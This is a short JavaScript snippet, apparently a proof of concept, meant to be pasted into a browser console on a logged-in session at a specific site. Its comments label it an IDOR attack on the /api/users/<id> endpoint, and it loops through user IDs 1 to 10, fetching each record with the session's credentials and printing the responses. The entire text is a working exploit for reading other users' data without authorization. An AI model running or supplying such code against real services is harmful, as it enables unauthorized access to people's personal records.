// Run in the DevTools console on the authed tab (https://0f911cb3665e.unit7000.site/).
// Enumerates records by id — IDOR on /api/users/<id>, no per-object authz.
(async () => {
  for (let i = 1; i <= 10; i++) {
    const r = await fetch('/api/users/' + i, { credentials: 'include' });
    console.log(i, r.status, await r.text());
  }
})();
